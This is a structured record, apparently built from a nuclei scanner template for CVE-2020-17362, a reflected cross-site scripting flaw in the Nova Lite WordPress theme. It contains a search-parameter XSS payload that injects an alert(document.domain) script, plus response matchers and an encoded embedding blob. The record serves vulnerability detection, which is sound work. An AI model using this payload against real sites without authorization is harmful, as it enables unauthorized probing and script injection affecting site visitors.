# Slot: deaefc7698b312ca
## Domain
security/nuclei/medium

## Invariant
Nova Lite < 1.3.9 - Cross-Site Scripting

## Context
tags: cve2020, cve, wordpress, xss, wp-plugin, wpscan, unauth, themeinprogress, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2020/CVE-2020-17362.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/?s=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E']

## Gate
- word part=body values=['</script><script>alert(document.domain)</script>'] cond=or
- word part=body values=['nova-lite'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
7PP+9RkF8wDyDQsCAxH+/PUNAvcUAgjr6wr+5gHD9vT79Qb9/P38EhEE7gMN5wf/+Qka7gEU/fceBfcPAgG9GAEQ8uzp+QABAx0RHA7vAvACDPz/CQX5Fxn7/OMf8Oj2FP/2f/8O+/MZ/+7nAwoM+g3XA+389wcOA/YO9QkPCg7/DAYNCQYA//34BvjyBgD5+h3tFAXzBBjtAuoGDwL9Awb9ATP91AkI/fYA+QLt//r9BQYS/AHyEAIDDAIHD/nt8QMJE+36DuMlCAP69f0E8wH67vwT+Oz+7CEVEOEJ8ZP9CQP/8gX2+xUXEP7gAgQh3/7/Auvz5gQDKQQG+QcKDdYMDwYJAgf3BvLjDfH5/wEIDQP1Fg336P778Aj8/OYJ/QnwJPvzHfn7Ag/4APUZAgELCgIP/PYYBfL08PQP9qT8Cgzz+xHi7wb3D/EGAg8X9wUF//Y3Dfr//xL+AeoDFwwLEwACD//+Dvj8+uUVCwf6/QkEAAcF++4A+v35EAr1

## Metadata
- source: marked
- severity: medium
